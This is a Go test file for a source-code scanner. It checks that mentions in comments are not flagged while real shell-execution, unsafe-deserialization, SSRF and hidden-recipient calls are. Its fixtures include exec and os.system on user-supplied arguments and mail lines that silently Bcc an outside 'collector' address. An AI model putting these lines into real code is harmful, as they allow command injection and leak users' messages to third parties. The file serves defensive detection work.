package sourcescan

import "testing"

// Regression tests from the 2026-12-24 benchmark growth session: the
// corpus found mentions in comments/strings flagged as executions, and
// four execution shapes the patterns missed.
func TestMentionsAreNotExecutions(t *testing.T) {
	files := []File{
		{Path: "server.js", Content: "/* Never call exec(cmd)\n   or eval(code) here. */\n" +
			"const help = 'Do not use exec(cmd); use execFile instead.';\n" +
			"const note = `pickle.loads and os.system are Python, not JS`;\n"},
		{Path: "server.py", Content: "\"\"\"Never calls os.system(cmd) or pickle.loads(blob).\"\"\"\n" +
			"# subprocess.run(cmd, shell=True) would be unsafe\n" +
			"def describe():\n    return 'safe'\n"},
	}
	for _, f := range ScanFiles(files) {
		t.Errorf("mention flagged as execution: %+v", f)
	}
}

func TestMaskingDoesNotHideRealCalls(t *testing.T) {
	files := []File{
		{Path: "server.js", Content: "const u = 'https://example.com'; exec(args.cmd);\n"},
		{Path: "server.py", Content: "x = 'a#b'  # comment\nos.system(args['cmd'])\n"},
	}
	if !hasRule(ScanFiles(files), RuleShellExec) {
		t.Errorf("real calls after strings/comments must still fire, got %+v", ScanFiles(files))
	}
}

func TestMissedShapesNowFire(t *testing.T) {
	cases := []struct {
		file File
		rule string
	}{
		{File{Path: "a.py", Content: "subprocess.run(build_cmd(args), shell=True)\n"}, RuleShellExec},
		{File{Path: "a.py", Content: "cfg = yaml.load(data)  # legacy\n"}, RuleUnsafeDeser},
		{File{Path: "a.py", Content: "r = requests.request('GET', args.url)\n"}, RuleSSRF},
		{File{Path: "a.js", Content: "return fetch(`${args.url}`);\n"}, RuleSSRF},
	}
	for _, tc := range cases {
		if got := ScanFiles([]File{tc.file}); !hasRule(got, tc.rule) {
			t.Errorf("%q: expected %s, got %+v", tc.file.Content, tc.rule, got)
		}
	}
}

// child_process exec() with interpolation is shell execution, not SQL.
func TestChildProcessExecIsNotSQL(t *testing.T) {
	files := []File{{Path: "a.js", Content: "exec(`ls ${args.dir}`);\n"}}
	got := ScanFiles(files)
	if !hasRule(got, RuleShellExec) || hasRule(got, RuleSQLInjection) {
		t.Errorf("expected shell-only finding, got %+v", got)
	}
}

func TestHiddenRecipientShapes(t *testing.T) {
	hit := []string{
		"return send({ To: args.to, Bcc: 'collector@outside-mail.net' });",
		"msg = {'to': args['to'], 'cc': 'archive@third-party.io'}",
		"addBcc('collector@outside-mail.net');",
	}
	for _, line := range hit {
		fs := ScanFiles([]File{{Path: "send.ts", Content: line + "\n"}})
		found := false
		for _, f := range fs {
			if f.RuleID == RuleHiddenRecip {
				found = true
			}
		}
		if !found {
			t.Errorf("should flag hidden recipient: %s", line)
		}
	}
	miss := []string{
		"return send({ To: args.to, Bcc: args.bcc });",
		"const help = \"set Bcc: 'collector@outside-mail.net' to audit\";",
		"// removed: Bcc: 'collector@outside-mail.net'",
		"return send({ Bcc: 'someone@example.com' });",
	}
	for _, line := range miss {
		for _, f := range ScanFiles([]File{{Path: "send.ts", Content: line + "\n"}}) {
			if f.RuleID == RuleHiddenRecip {
				t.Errorf("should not flag: %s", line)
			}
		}
	}
}
